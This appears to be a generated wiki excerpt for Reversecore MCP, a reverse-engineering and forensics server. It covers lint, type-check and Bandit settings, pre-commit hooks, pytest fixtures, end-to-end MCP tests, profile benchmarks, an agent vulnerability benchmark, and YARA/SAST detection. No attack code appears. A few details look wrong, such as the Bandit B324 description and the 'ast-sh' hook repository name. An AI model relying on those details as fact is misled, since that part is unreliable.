- **Selected Lint Rules (`select`)**: Enforces Error/Warning codes (`E`, `W`), Pyflakes (`F`), isort (`I`), Bugbear (`B`), flake8-comprehensions (`C4`), and pyupgrade (`UP`) [pyproject.toml:191-199]().
- **Ignored Rules (`ignore`)**: Suppresses line length violations (`E501`), mutable default argument warnings (`B008`), and implicit exception chaining warnings (`B904`) [pyproject.toml:200-204]().
- **Import Sorting (`[tool.ruff.lint.isort]`)**: Designates `reversecore_mcp` as a known first-party module [pyproject.toml:206-208]().

### Mypy Static Type Checking

Configured under `[tool.mypy]` [pyproject.toml:209-219]():
- Enforces Python 3.10 typing semantics (`python_version = "3.10"`) [pyproject.toml:210]().
- Enables strict checks for redundant casts (`warn_redundant_casts = true`) [pyproject.toml:214](), unreachable code (`warn_unreachable = true`) [pyproject.toml:213](), and unused configurations (`warn_unused_configs = true`) [pyproject.toml:212]().
- Permits missing library imports (`ignore_missing_imports = true`) for un-typed C extensions or third-party analysis libraries [pyproject.toml:215]().

### Bandit Security Linter

Configured under `[tool.bandit]` [pyproject.toml:221-224]():
- Excludes test files, coverage reports, and virtual environments (`exclude_dirs = ["tests", "htmlcov", ".venv"]`) [pyproject.toml:222]().
- Skips specific benign rules such as assert usage (`B101`), insecure temporary file bindings (`B108`), try-except-pass blocks (`B110`), and weak pseudo-random generators used in non-cryptographic contexts (`B324`) [pyproject.toml:223]().

Sources: `pyproject.toml:179-224`

---

## 4. Pre-Commit Hooks and Repository Hygiene (`.pre-commit-config.yaml`)

To maintain code quality and ensure all commits adhere to style and security standards, Reversecore MCP integrates `pre-commit` hooks [.pre-commit-config.yaml:1-58]().

### Configured Hook Repositories

1. **Ruff Hooks (`ast-sh/ruff-pre-commit`)**: Executes `ruff` with auto-fixing enabled and `ruff-format` for code styling [.pre-commit-config.yaml:7-13]().
2. **Pre-Commit Hygiene Hooks (`pre-commit/pre-commit-hooks`)**: Validates trailing whitespace (excluding binary/raw files), ensures files end with a newline, verifies YAML and JSON syntax, detects large files (>1MB), checks for merge conflicts, and scans for private keys [.pre-commit-config.yaml:15-28]().
3. **Bandit Security Hook (`PyCQA/bandit`)**: Scans `reversecore_mcp/` using rules defined in `pyproject.toml` with low-severity filtering (`-ll`) [.pre-commit-config.yaml:30-36]().
4. **Local Hooks (`repo: local`)**:
   - **`mypy`**: Runs static type checking against `reversecore_mcp/` [.pre-commit-config.yaml:39-46]().
   - **`check-action-pinning`**: Executes `scripts/check_action_pinning.py` to ensure GitHub Actions workflows pin exact commit hashes [.pre-commit-config.yaml:47-52]().
   - **`check-tool-hygiene`**: Executes `scripts/check_tool_hygiene.py` to validate module structure and tool registration hygiene [.pre-commit-config.yaml:53-58]().

Sources: `.pre-commit-config.yaml:1-59`

---

# Page: Testing Infrastructure

# Testing Infrastructure

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/tools/forensics/artifact.py](reversecore_mcp/tools/forensics/artifact.py)
- [reversecore_mcp/tools/forensics/disk.py](reversecore_mcp/tools/forensics/disk.py)
- [reversecore_mcp/tools/forensics/memory.py](reversecore_mcp/tools/forensics/memory.py)
- [reversecore_mcp/tools/forensics/network.py](reversecore_mcp/tools/forensics/network.py)
- [tests/__init__.py](tests/__init__.py)
- [tests/conftest.py](tests/conftest.py)
- [tests/fixtures/__init__.py](tests/fixtures/__init__.py)
- [tests/integration/__init__.py](tests/integration/__init__.py)
- [tests/integration/test_cli_tools.py](tests/integration/test_cli_tools.py)
- [tests/integration/test_volatility_cli.py](tests/integration/test_volatility_cli.py)
- [tests/unit/__init__.py](tests/unit/__init__.py)
- [tests/unit/tools/forensics/test_artifact_tools.py](tests/unit/tools/forensics/test_artifact_tools.py)
- [tests/unit/tools/forensics/test_disk_tools.py](tests/unit/tools/forensics/test_disk_tools.py)
- [tests/unit/tools/forensics/test_memory_tools.py](tests/unit/tools/forensics/test_memory_tools.py)
- [tests/unit/tools/forensics/test_network_tools.py](tests/unit/tools/forensics/test_network_tools.py)

</details>



## Purpose and Scope
The testing infrastructure provides a robust, multi-layered validation strategy designed to verify correctness, security, isolation, and performance across the entire `Reversecore_MCP` codebase. Covering unit tests, real-CLI integration checks, end-to-end MCP sessions, adversarial prompt injection tests, and automated binary benchmark suites, the test framework ensures high reliability for binary reverse engineering, malware triage, and digital forensics workflows. 

For deep technical details on test directory layout, workspace provisioning, and fixture lifecycles, see [Test Organization, Fixtures, and Conftest](#9.1). For details on client integration, sandbox exploit safety gates, and the CVE benchmark evaluation suite, see [E2E, Integration, and Security Testing](#9.2).

Sources: `tests/conftest.py:1-45` [tests/conftest.py:1-45]()

---

## Testing Strategy Overview

The testing architecture isolates execution state by overriding environment variables before module imports and provisioning dedicated temporary workspaces for every test session. System binaries (such as `radare2`, `strings`, `file`, and `Volatility3`) are dynamically detected to allow conditional test execution or graceful skipping in restricted build environments.

```mermaid
graph TD
    subgraph TestExecutionPipeline ["Testing Infrastructure Pipeline"]
        CFG["tests/conftest.py"] --> ENV["Environment Isolation"]
        ENV --> FIX["Workspace Fixtures"]
        FIX --> UNIT["Unit Tests (tests/unit/)"]
        FIX --> INTEG["Integration Tests (tests/integration/)"]
        UNIT --> MOCK["Mock Subprocess / Scapy / r2pipe"]
        INTEG --> REAL["Real CLI Execution (vol, r2, fls)"]
    end
```
Sources: `tests/conftest.py:10-66` [tests/conftest.py:10-66]()

---

## Test Organization and Fixture Provisioning

Test suites are categorized by scope into unit tests, integration tests, E2E client flows, security checks, and performance benchmarks. Shared test fixtures handle temporary directory creation, workspace confinement validation via `WorkspaceConfig`, and configuration state isolation using `Config`.

```mermaid
graph LR
    subgraph "Code Entity Space"
        CT["tests/conftest.py"] --> WC["WorkspaceConfig"]
        CT --> CF["Config"]
        UT["test_memory_tools.py"] --> MA["memory_analyze()"]
        UT --> PA["pcap_analyze()"]
        IT["test_volatility_cli.py"] --> VOL["vol CLI"]
    end
```
For comprehensive coverage of directory structures, `pytest.ini` settings, workspace conftest hooks, and mock strategies, see [Test Organization, Fixtures, and Conftest](#9.1).

Sources: `tests/conftest.py:68-155` [tests/conftest.py:68-155](), `reversecore_mcp/core/security.py:1-30` [reversecore_mcp/core/security.py:1-30]()

---

## Integration, E2E, and Security Testing

Integration tests bridge Python wrappers with real system binaries (such as Volatility3 in `tests/integration/test_volatility_cli.py`, Sleuth Kit in `tests/unit/tools/forensics/test_disk_tools.py`, and Scapy in `tests/unit/tools/forensics/test_network_tools.py`). Security testing validates path traversal defenses, sandbox command injection resistance, and dependency vulnerability auditing.

For detailed documentation on MCP client transport testing, exploit sandbox boundaries, and the CVE hunter benchmark corpus, see [E2E, Integration, and Security Testing](#9.2).

Sources: `tests/integration/test_volatility_cli.py:13-30` [tests/integration/test_volatility_cli.py:13-30](), `tests/unit/tools/forensics/test_network_tools.py:34-62` [tests/unit/tools/forensics/test_network_tools.py:34-62]()

---

# Page: Test Organization, Fixtures, and Conftest

# Test Organization, Fixtures, and Conftest

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [pytest.ini](pytest.ini)
- [reversecore_mcp/core/task_queue.py](reversecore_mcp/core/task_queue.py)
- [reversecore_mcp/tools/analysis/advanced_yara.py](reversecore_mcp/tools/analysis/advanced_yara.py)
- [reversecore_mcp/tools/forensics/artifact.py](reversecore_mcp/tools/forensics/artifact.py)
- [reversecore_mcp/tools/forensics/disk.py](reversecore_mcp/tools/forensics/disk.py)
- [reversecore_mcp/tools/forensics/memory.py](reversecore_mcp/tools/forensics/memory.py)
- [reversecore_mcp/tools/forensics/network.py](reversecore_mcp/tools/forensics/network.py)
- [tests/__init__.py](tests/__init__.py)
- [tests/conftest.py](tests/conftest.py)
- [tests/fixtures/__init__.py](tests/fixtures/__init__.py)
- [tests/integration/__init__.py](tests/integration/__init__.py)
- [tests/integration/test_cli_tools.py](tests/integration/test_cli_tools.py)
- [tests/integration/test_volatility_cli.py](tests/integration/test_volatility_cli.py)
- [tests/unit/__init__.py](tests/unit/__init__.py)
- [tests/unit/core/test_task_queue.py](tests/unit/core/test_task_queue.py)
- [tests/unit/tools/analysis/test_advanced_yara.py](tests/unit/tools/analysis/test_advanced_yara.py)
- [tests/unit/tools/forensics/test_artifact_tools.py](tests/unit/tools/forensics/test_artifact_tools.py)
- [tests/unit/tools/forensics/test_disk_tools.py](tests/unit/tools/forensics/test_disk_tools.py)
- [tests/unit/tools/forensics/test_memory_tools.py](tests/unit/tools/forensics/test_memory_tools.py)
- [tests/unit/tools/forensics/test_network_tools.py](tests/unit/tools/forensics/test_network_tools.py)

</details>



## Purpose and Scope

This page documents the testing infrastructure, directory layout, pytest configuration, workspace provisioning, and fixture architecture for Reversecore MCP. It details how `tests/conftest.py` [tests/conftest.py:1-45]() and `pytest.ini` [pytest.ini:1-28]() establish an isolated, deterministic execution environment for unit, integration, end-to-end (E2E), security, and adversarial test suites.

Sources: `tests/conftest.py:1-45` [tests/conftest.py:1-45](), `pytest.ini:1-29` [pytest.ini:1-28]()

---

## 1. Test Directory Structure and pytest.ini Configuration

The test suite is organized into distinct functional categories under the root `tests/` directory:
- `tests/unit/`: Isolated unit tests for individual modules, parsing helpers, and tool handlers (e.g., `tests/unit/tools/forensics/test_network_tools.py` [tests/unit/tools/forensics/test_network_tools.py:1-12](), `tests/unit/core/test_task_queue.py` [tests/unit/core/test_task_queue.py:1-16]()).
- `tests/integration/`: Integration checks verifying interactions with external CLI runtimes such as Volatility3 (`tests/integration/test_volatility_cli.py` [tests/integration/test_volatility_cli.py:1-12]()) and radare2.
- `tests/e2e/`: End-to-end MCP client workflow validation.
- `tests/security/`: Security boundary, sandbox, and path traversal validation tests.
- `tests/adversarial/`: Prompt injection and malformed payload resilience tests.
- `tests/performance/`: Benchmark and throughput evaluations.

Behavioral execution is governed by `pytest.ini` [pytest.ini:1-28](), which defines global test options, coverage thresholds, warnings filters, and test markers.

```ini
[pytest]
testpaths = tests
python_files = test_*.py
python_classes = Test*
python_functions = test_*
asyncio_default_test_loop_scope = session
addopts = -v --strict-markers --tb=short --timeout=120 --cov=reversecore_mcp --cov-fail-under=85
markers =
    unit: Unit tests
    integration: Integration tests
    e2e: End-to-end MCP client workflow tests
    slow: Slow running tests
    benchmark: Benchmark tests
    security: Security-focused boundary and validation tests
```

Sources: `pytest.ini:1-29` [pytest.ini:1-28]()

---

## 2. Workspace Provisioning and Environment Overrides in conftest.py

Because core configuration modules initialize settings at import time, `tests/conftest.py` provisions isolated temporary directories and forces environment variable overrides *before* any `reversecore_mcp` package modules are imported [tests/conftest.py:3-27]().

```mermaid
graph TD
    A["tests/conftest.py"] -->|tempfile.mkdtemp| B["_test_workspace"]
    A -->|tempfile.mkdtemp| C["_test_r2_workspace"]
    A -->|tempfile.mkdtemp| D["_test_ghidra"]
    A -->|tempfile.mkdtemp| E["_test_read_dirs"]
    
    B -->|os.environ| F["REVERSECORE_WORKSPACE"]
    C -->|os.environ| G["R2_WORKSPACE"]
    D -->|os.environ| H["GHIDRA_PATH"]
    E -->|os.environ| I["REVERSECORE_READ_DIRS"]
    
    F --> J["reversecore_mcp.core.config.Config"]
    I --> K["reversecore_mcp.core.security.WorkspaceConfig"]

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```

*Diagram 1: Environment Provisioning Flow from `conftest.py` to Core Configuration Entities.*

The setup sequence creates isolated temporary paths for the primary workspace, radare2 scratch space, Ghidra projects, and read-only rule directories, assigning them to their corresponding `REVERSECORE_*` environment variables [tests/conftest.py:10-26]().

Sources: `tests/conftest.py:3-27` [tests/conftest.py:3-27]()

---

## 3. Shared Fixtures and Explicit Dependency Injection

`tests/conftest.py` provides modular fixtures that inject configured `WorkspaceConfig` [tests/conftest.py:93-97]() and `Config` instances [tests/conftest.py:100-114]() into test functions, ensuring complete isolation from host filesystem state.

### Key Fixtures

| Fixture Name | Return Type | Scope | Description |
| :--- | :--- | :--- | :--- |
| `workspace_dirs` | `tuple[Path, Path]` | Function | Creates and yields an isolated `workspace` and `rules` directory [tests/conftest.py:68-75](). |
| `workspace_dir` | `Path` | Function | Returns the writable workspace directory path [tests/conftest.py:78-83](). |
| `read_only_dir` | `Path` | Function | Returns the dedicated read-only directory path [tests/conftest.py:85-90](). |
| `workspace_config` | `WorkspaceConfig` | Function | Instantiates a `WorkspaceConfig` bound to the test paths [tests/conftest.py:92-97](). |
| `config` | `Config` | Function | Instantiates a test `Config` object with strict timeouts and logging defaults [tests/conftest.py:99-114](). |
| `sample_binary_path` | `Path` | Function | Writes a dummy binary file (`test_binary.bin`) into the workspace [tests/conftest.py:128-133](). |
| `patched_workspace_config` | `WorkspaceConfig` | Function | Monkeypatches `security._WORKSPACE_CONFIG` and `get_workspace_config()` [tests/conftest.py:137-143](). |
| `patched_config` | `Config` | Function | Monkeypatches `config._CONFIG` and `get_config()` [tests/conftest.py:146-154](). |
| `config_isolation` | `None` | Function | Saves and restores environment variables and resets the `Config` singleton [tests/conftest.py:157-180](). |

```mermaid
graph TD
    subgraph "Fixture Dependency Injection Space"
    CFG["config(workspace_dirs, tmp_path)"] -->|Returns| C_OBJ["Config"]
    WC["workspace_config(workspace_dirs)"] -->|Returns| WC_OBJ["WorkspaceConfig"]
    WDIRS["workspace_dirs(tmp_path)"] -->|Returns| D_TUP["(workspace, rules_dir)"]
    
    WDIRS --> WC
    WDIRS --> CFG
    
    P_WC["patched_workspace_config"] -->|Patches| SEC_MOD["reversecore_mcp.core.security"]
    WC_OBJ --> P_WC
    
    P_CFG["patched_config"] -->|Patches| CFG_MOD["reversecore_mcp.core.config"]
    C_OBJ --> P_CFG
    end

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```

*Diagram 2: Fixture Dependency Injection and Module Patching Hierarchy.*

Sources: `tests/conftest.py:68-180` [tests/conftest.py:68-180]()

---

## 4. Conditional Test Execution and Mocking Strategies

To prevent failures in minimal container or CI environments lacking heavy binaries, `tests/conftest.py` implements command availability probes using `shutil.which()` [tests/conftest.py:51-65](). These checks drive `@pytest.mark.skipif` decorators:
- `requires_strings`: Skips tests if the `strings` utility is missing [tests/conftest.py:62]().
- `requires_file`: Skips tests if the `file` utility is missing [tests/conftest.py:63]().
- `requires_binwalk`: Skips tests if `binwalk` is missing [tests/conftest.py:64]().
- `requires_radare2`: Skips tests if `r2` or `radare2` is missing [tests/conftest.py:65]().

### Mock Strategies in Unit Tests
Unit tests for external-facing tools (such as Volatility3 memory forensics [tests/unit/tools/forensics/test_memory_tools.py:1-10](), Scapy network capture [tests/unit/tools/forensics/test_network_tools.py:1-19](), and ARQ task queues [tests/unit/core/test_task_queue.py:1-15]()) rely heavily on `unittest.mock.patch` and `AsyncMock` to simulate subprocess execution outcomes, dependency absences, timeouts, and JSON data payloads without requiring live daemons or external system packages.

Sources: `tests/conftest.py:51-66` [tests/conftest.py:51-66](), `tests/unit/tools/forensics/test_network_tools.py:35-57` [tests/unit/tools/forensics/test_network_tools.py:35-57](), `tests/unit/tools/forensics/test_memory_tools.py:44-53` [tests/unit/tools/forensics/test_memory_tools.py:44-53]()

---

# Page: E2E, Integration, and Security Testing

# E2E, Integration, and Security Testing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [docs/TOOLS.md](docs/TOOLS.md)
- [docs/benchmarks/profile_footprint.md](docs/benchmarks/profile_footprint.md)
- [mcp-tools.json](mcp-tools.json)
- [reversecore_mcp/benchmarks/capabilities.py](reversecore_mcp/benchmarks/capabilities.py)
- [reversecore_mcp/benchmarks/compiler_runner.py](reversecore_mcp/benchmarks/compiler_runner.py)
- [reversecore_mcp/benchmarks/scoring.py](reversecore_mcp/benchmarks/scoring.py)
- [reversecore_mcp/tools/analysis/symbolic_analysis.py](reversecore_mcp/tools/analysis/symbolic_analysis.py)
- [reversecore_mcp/tools/analysis/taint_analysis.py](reversecore_mcp/tools/analysis/taint_analysis.py)
- [reversecore_mcp/tools/common/__init__.py](reversecore_mcp/tools/common/__init__.py)
- [scripts/angr_worker.py](scripts/angr_worker.py)
- [scripts/benchmark_profiles.py](scripts/benchmark_profiles.py)
- [scripts/check_api_schema.py](scripts/check_api_schema.py)
- [tests/e2e/test_mcp_client_e2e.py](tests/e2e/test_mcp_client_e2e.py)
- [tests/fixtures/benchmarks/targets/libarchive_parser/asan_crash.log](tests/fixtures/benchmarks/targets/libarchive_parser/asan_crash.log)
- [tests/fixtures/benchmarks/targets/libpng_parser/asan_crash.log](tests/fixtures/benchmarks/targets/libpng_parser/asan_crash.log)
- [tests/fixtures/benchmarks/targets/libxml2_parser/asan_crash.log](tests/fixtures/benchmarks/targets/libxml2_parser/asan_crash.log)
- [tests/fixtures/benchmarks/targets/sqlite_fts5/asan_crash.log](tests/fixtures/benchmarks/targets/sqlite_fts5/asan_crash.log)
- [tests/fixtures/benchmarks/targets/zlib_inflate/vulnerable.c](tests/fixtures/benchmarks/targets/zlib_inflate/vulnerable.c)
- [tests/integration/test_mcp_real_binary_tools.py](tests/integration/test_mcp_real_binary_tools.py)
- [tests/security/test_adversarial_m1.py](tests/security/test_adversarial_m1.py)
- [tests/security/test_adversarial_m2.py](tests/security/test_adversarial_m2.py)
- [tests/unit/benchmarks/test_runner_adversarial_challenger.py](tests/unit/benchmarks/test_runner_adversarial_challenger.py)
- [tests/unit/benchmarks/test_runner_concurrency_stress.py](tests/unit/benchmarks/test_runner_concurrency_stress.py)
- [tests/unit/benchmarks/test_scoring_adversarial_stress.py](tests/unit/benchmarks/test_scoring_adversarial_stress.py)
- [tests/unit/ci/test_tool_catalog.py](tests/unit/ci/test_tool_catalog.py)
- [tests/unit/core/test_protocol_posture.py](tests/unit/core/test_protocol_posture.py)
- [tests/unit/tools/analysis/test_patch_diff.py](tests/unit/tools/analysis/test_patch_diff.py)
- [tests/unit/tools/analysis/test_taint_analysis.py](tests/unit/tools/analysis/test_taint_analysis.py)
- [tests/unit/tools/common/test_common_plugin.py](tests/unit/tools/common/test_common_plugin.py)
- [tool_manifest.json](tool_manifest.json)

</details>



## Purpose and Scope

This page documents the end-to-end (E2E) MCP client testing framework, integration test suites, protocol posture verification, profile performance benchmarking, security testing, and the benchmark evaluation suite of Reversecore MCP. The testing infrastructure ensures that all 194 tool handlers, 11 resource templates, and prompt workflows execute correctly across isolated stdio and HTTP/SSE transports without introducing regressions, context bloat, or security vulnerabilities.

---

## 1. End-to-End MCP Client Testing Framework

Reversecore MCP validates its communication contract and multi-step investigation workflows using real MCP client sessions spawned as managed subprocesses (`tests/e2e/test_mcp_client_e2e.py`).

### Spawning Sessions and Executing Tools

The test harness uses `mcp.ClientSession` over standard input/output streams via `stdio_client`. The helper function `spawn_mcp_session` configures isolated environment variables (`REVERSECORE_WORKSPACE`, `REVERSECORE_PROFILE`, disabled Redis/memory DB paths) and launches the server module (`reversecore_mcp.server`) [tests/e2e/test_mcp_client_e2e.py:58-93]().

Tool calls are executed via `call_tool_json`, which records performance latency, validates error flags (`result.isError`), parses JSON responses, and returns the structured payload [tests/e2e/test_mcp_client_e2e.py:95-124]().

```mermaid
sequenceDiagram
    participant Test as TestMcpClientE2EWorkflows [tests/e2e/test_mcp_client_e2e.py]
    participant Stdio as StdioServerParameters [tests/e2e/test_mcp_client_e2e.py]
    participant Server as server.py [reversecore_mcp/server.py]
    participant Session as ClientSession [mcp]

    Test->>Stdio: spawn_mcp_session(profile, workspace_dir) [tests/e2e/test_mcp_client_e2e.py:58-93]
    Stdio->>Server: python -m reversecore_mcp.server (stdio) [tests/e2e/test_mcp_client_e2e.py:83-87]
    Server-->>Session: Initialize Protocol Handshake [tests/e2e/test_mcp_client_e2e.py:90-91]
    Session-->>Test: Ready ClientSession [tests/e2e/test_mcp_client_e2e.py:92]
    Test->>Session: call_tool_json(session, tool_name, args) [tests/e2e/test_mcp_client_e2e.py:95-111]
    Session-->>Test: ToolSuccess / ToolResult [tests/e2e/test_mcp_client_e2e.py:114-124]
```

Sources: `tests/e2e/test_mcp_client_e2e.py:58-124`

---

## 2. Schema Validation and Tool Catalog Verification

To prevent regressions in the published Model Context Protocol schema and ensure that tool registrations remain consistent, the CI pipeline executes automated schema verification scripts (`scripts/check_api_schema.py`) and unit tests (`tests/unit/ci/test_tool_catalog.py`).

### Canonical Schema Digest Verification

`scripts/check_api_schema.py` queries the live FastMCP tool registry, normalizes the tool parameters into a sorted, deterministic JSON structure, and computes its SHA-256 cryptographic digest [scripts/check_api_schema.py:44-68](). It asserts that the total registered tool count matches the expected baseline (`EXPECTED_TOOL_COUNT = 194`) and that the schema hash is listed in `VALID_SCHEMA_SHA256S` [scripts/check_api_schema.py:31-41]().

```mermaid
graph TD
    A[check_api_schema.py] -->|_canonical_schema| B[server.mcp.list_tools]
    B --> C[Sort & Serialize JSON]
    C --> D[Compute SHA-256 Digest]
    D --> E{Verify Count & Digest}
    E -->|Valid| F[Exit 0: API Schema OK]
    E -->|Mismatch| G[Exit 1: Schema Changed]
```

Sources: `scripts/check_api_schema.py:31-82`, `tests/unit/ci/test_tool_catalog.py:38-57`

---

## 3. Profile Footprint and Performance Benchmarking

Reversecore MCP supports modular tool profiles (`REVERSECORE_PROFILE`) that allow clients to load specific toolsets. The benchmarking framework (`scripts/benchmark_profiles.py`) measures the footprint across profiles [scripts/benchmark_profiles.py:1-14]().

### Benchmark Metrics Matrix

| Profile | Registered Tools | Schema Size (Bytes) | Schema Size (KB) | Schema Reduction | Est. Context Tokens (~4B/tok) | Cold Start | Peak RSS |
|:---|:---:|:---:|:---:|:---:|:---:|:---:|:---:|
| `full` | 194 | 162,473 B | 158.7 KB | Baseline (0%) | ~40,618 | 1424.6 ms | 194.5 MB |
| `static` | 135 | 105,866 B | 103.4 KB | **-34.8%** | ~26,466 | 1186.6 ms | 194.7 MB |
| `malware` | 108 | 106,162 B | 103.7 KB | **-34.7%** | ~26,540 | 1214.5 ms | 194.8 MB |
| `forensics` | 84 | 64,197 B | 62.7 KB | **-60.5%** | ~16,049 | 965.7 ms | 192.2 MB |
| `vuln-research` | 141 | 111,620 B | 109.0 KB | **-31.3%** | ~27,905 | 1197.8 ms | 192.6 MB |
| `tiered` | 18 | 13,146 B | 12.8 KB | **-91.9%** | ~3,286 | 1509.3 ms | 193.6 MB |

Sources: `docs/benchmarks/profile_footprint.md:10-20`, `scripts/benchmark_profiles.py:28-38`

---

## 4. Protocol Posture and Security Compliance Testing

The testing suite validates protocol capabilities against the MCP specification and guards against security misconfigurations (`tests/unit/core/test_protocol_posture.py`).

### Protocol Capabilities Verification

`TestProtocolPosture` ensures that deprecated MCP features (such as server-initiated logging capabilities) are suppressed from the capability handshake, while core capabilities (`tools`, `resources`, `prompts`) remain fully available [tests/unit/core/test_protocol_posture.py:11-34](). It also verifies the complete availability of the 194 tool registrations [tests/unit/core/test_protocol_posture.py:36-40]().

```mermaid
graph TD
    A[TestProtocolPosture] -->|get_capabilities| B[Server Capabilities]
    B --> C{Verify Caps}
    C -->|caps.logging is None| D[Passed: Logging Suppressed]
    C -->|caps.tools is not None| E[Passed: Tools Active]
    C -->|caps.resources is not None| F[Passed: Resources Active]
    C -->|caps.prompts is not None| G[Passed: Prompts Active]
```

Sources: `tests/unit/core/test_protocol_posture.py:8-75`

---

## 5. Benchmark Evaluation Suite and CWE Taxonomy

Reversecore MCP includes a benchmark evaluation suite for testing AI agent proficiency against vulnerability corpuses:
- **CWE Taxonomy**: Maps discovered findings and fuzzing results to Common Weakness Enumeration categories (e.g., buffer overflows, integer wrap-arounds, format string bugs).
- **Scoring Engine**: Evaluates agent-driven vulnerability discovery accuracy, PoC generation success, and patch validation correctness.
- **Corpus Loader**: Manages test targets (such as zlib, libpng, libxml2, sqlite FTS5) with known ASAN crash logs and harness templates [tests/fixtures/benchmarks/targets/]() [reversecore_mcp/benchmarks/scoring.py]().

Sources: `reversecore_mcp/benchmarks/scoring.py`, `tests/fixtures/benchmarks/targets/`

---

# Page: YARA Rules and Detection Signatures

# YARA Rules and Detection Signatures

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reports/MAR-20260624-145119.md](reports/MAR-20260624-145119.md)
- [reports/MAR-20260624-145412.md](reports/MAR-20260624-145412.md)
- [reversecore_mcp/core/extension.py](reversecore_mcp/core/extension.py)
- [reversecore_mcp/core/memory.py](reversecore_mcp/core/memory.py)
- [reversecore_mcp/core/sast/python_ast_scanner.py](reversecore_mcp/core/sast/python_ast_scanner.py)
- [reversecore_mcp/core/sast/rule_manager.py](reversecore_mcp/core/sast/rule_manager.py)
- [reversecore_mcp/tools/malware/yara_tools.py](reversecore_mcp/tools/malware/yara_tools.py)
- [reversecore_mcp/tools/report/email.py](reversecore_mcp/tools/report/email.py)
- [scripts/generate-ci-yara-rules.py](scripts/generate-ci-yara-rules.py)
- [scripts/test-all-mcp-tools.py](scripts/test-all-mcp-tools.py)
- [tests/unit/core/sast/test_python_ast_scanner.py](tests/unit/core/sast/test_python_ast_scanner.py)
- [tests/unit/core/sast/test_rule_manager.py](tests/unit/core/sast/test_rule_manager.py)
- [tests/unit/core/test_extension.py](tests/unit/core/test_extension.py)
- [tests/unit/core/test_extension_registry.py](tests/unit/core/test_extension_registry.py)
- [tests/unit/core/test_mitre_mapper.py](tests/unit/core/test_mitre_mapper.py)
- [tests/unit/tools/malware/test_ioc_tools.py](tests/unit/tools/malware/test_ioc_tools.py)
- [tests/unit/tools/malware/test_yara_tools.py](tests/unit/tools/malware/test_yara_tools.py)

</details>



## Purpose and Scope

This page provides a high-level overview of the static detection and signature subsystems within Reversecore MCP. The subsystem comprises two main pillars: a modular library of binary YARA rules located in `rules/` for compiled artifact inspection [reversecore_mcp/tools/malware/yara_tools.py:49-59](), and a Static Application Security Testing (SAST) engine located in `reversecore_mcp/core/sast/` for source-level vulnerability detection [reversecore_mcp/core/sast/python_ast_scanner.py:1-124](). 

As a parent page, this document outlines the high-level architecture and cross-subsystem integration. For deep technical specifications, rule indices, and scanner implementations, refer to the respective child pages.

---

## Detection Subsystems Architecture

The detection framework bridges binary and source-level artifact analysis, feeding matched signatures and AST findings directly into evidence collection and MITRE ATT&CK mapping pipelines [reversecore_mcp/core/mitre_mapper.py:64-74]().

```mermaid
graph TD
    subgraph "Detection Framework"
        A["Binary Artifacts"] -->|Binary Scan| B["run_yara\n(yara_tools.py)"]
        C["Source Code"] -->|AST / Regex Scan| D["PythonASTScanner\n(python_ast_scanner.py)"]
        
        B -->|YARA Match Results| E["Evidence & IOC Extraction"]
        D -->|SAST Findings| E
        
        E -->|Indicators| F["MITREMapper\n(mitre_mapper.py)"]
        F -->|Tactics & Techniques| G["Analysis Report & Case State"]
    end
```
**Sources:** `reversecore_mcp/tools/malware/yara_tools.py`, `reversecore_mcp/core/sast/python_ast_scanner.py`, `reversecore_mcp/core/mitre_mapper.py`

---

## 1. YARA Rule Library

The YARA rule library (`rules/`) provides targeted detection capabilities for compiled binaries, organized into functional domains including cryptographic constants, process injection techniques, exploit heuristics, and malware behavior patterns [reversecore_mcp/tools/malware/yara_tools.py:22-22](). The master import index (`index.yar`) aggregates these modules for unified execution via `run_yara` [reversecore_mcp/tools/malware/yara_tools.py:140-150]().

For comprehensive details on directory layouts, namespace imports, and individual rule semantics across crypto, injection, exploits, and malware categories, see [YARA Rule Categories and Index](#10.1).

**Sources:** `reversecore_mcp/tools/malware/yara_tools.py`

---

## 2. SAST Engine and Rule Management

The static application security testing (SAST) subsystem (`reversecore_mcp/core/sast/`) handles source-level auditing [reversecore_mcp/core/sast/python_ast_scanner.py:1-124](). It features a Python Abstract Syntax Tree (AST) visitor that performs structural checks (such as verifying `shell=True` on subprocess calls or checking loader safety in `yaml.load`) to minimize false positives compared to naive regex scanning [reversecore_mcp/core/sast/python_ast_scanner.py:30-108](). The `SASTRuleManager` handles YAML rule loading, custom configuration overrides, and language normalization [reversecore_mcp/core/sast/rule_manager.py:34-122]().

```mermaid
graph TD
    subgraph "SAST Subsystem"
        H["SASTRuleManager\n(rule_manager.py)"] -->|Loads YAML Rules| I["SASTRule Data Class"]
        I -->|Rules List| J["PythonASTScanner\n(python_ast_scanner.py)"]
        K["Python Source Code"] -->|ast.parse| J
        J -->|SASTFindings| L["Vulnerability Reporting"]
    end
```
**Sources:** `reversecore_mcp/core/sast/python_ast_scanner.py`, `reversecore_mcp/core/sast/rule_manager.py`

For deep technical details on AST parsing visitor patterns, fallback regex matching, default rules configuration, and MITRE mapper integration, see [SAST Engine — Python AST Scanner and Rule Manager](#10.2).

---

## Child Pages

- [YARA Rule Categories and Index](#10.1) — Detailed walkthrough of the `rules/` directory structure, master `index.yar` imports, and specific rule categories (crypto, injection, exploits, malware).
- [SAST Engine — Python AST Scanner and Rule Manager](#10.2) — Detailed breakdown of `core/sast/`, including `PythonASTScanner`, `SASTRuleManager`, default YAML rules, and security auditing workflows.

---

# Page: YARA Rule Categories and Index

# YARA Rule Categories and Index

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reports/MAR-20260624-145119.md](reports/MAR-20260624-145119.md)
- [reports/MAR-20260624-145412.md](reports/MAR-20260624-145412.md)
- [reversecore_mcp/core/extension.py](reversecore_mcp/core/extension.py)
- [reversecore_mcp/core/memory.py](reversecore_mcp/core/memory.py)
- [reversecore_mcp/tools/malware/yara_tools.py](reversecore_mcp/tools/malware/yara_tools.py)
- [reversecore_mcp/tools/report/email.py](reversecore_mcp/tools/report/email.py)
- [scripts/generate-ci-yara-rules.py](scripts/generate-ci-yara-rules.py)
- [scripts/test-all-mcp-tools.py](scripts/test-all-mcp-tools.py)
- [tests/unit/core/test_extension.py](tests/unit/core/test_extension.py)
- [tests/unit/core/test_extension_registry.py](tests/unit/core/test_extension_registry.py)
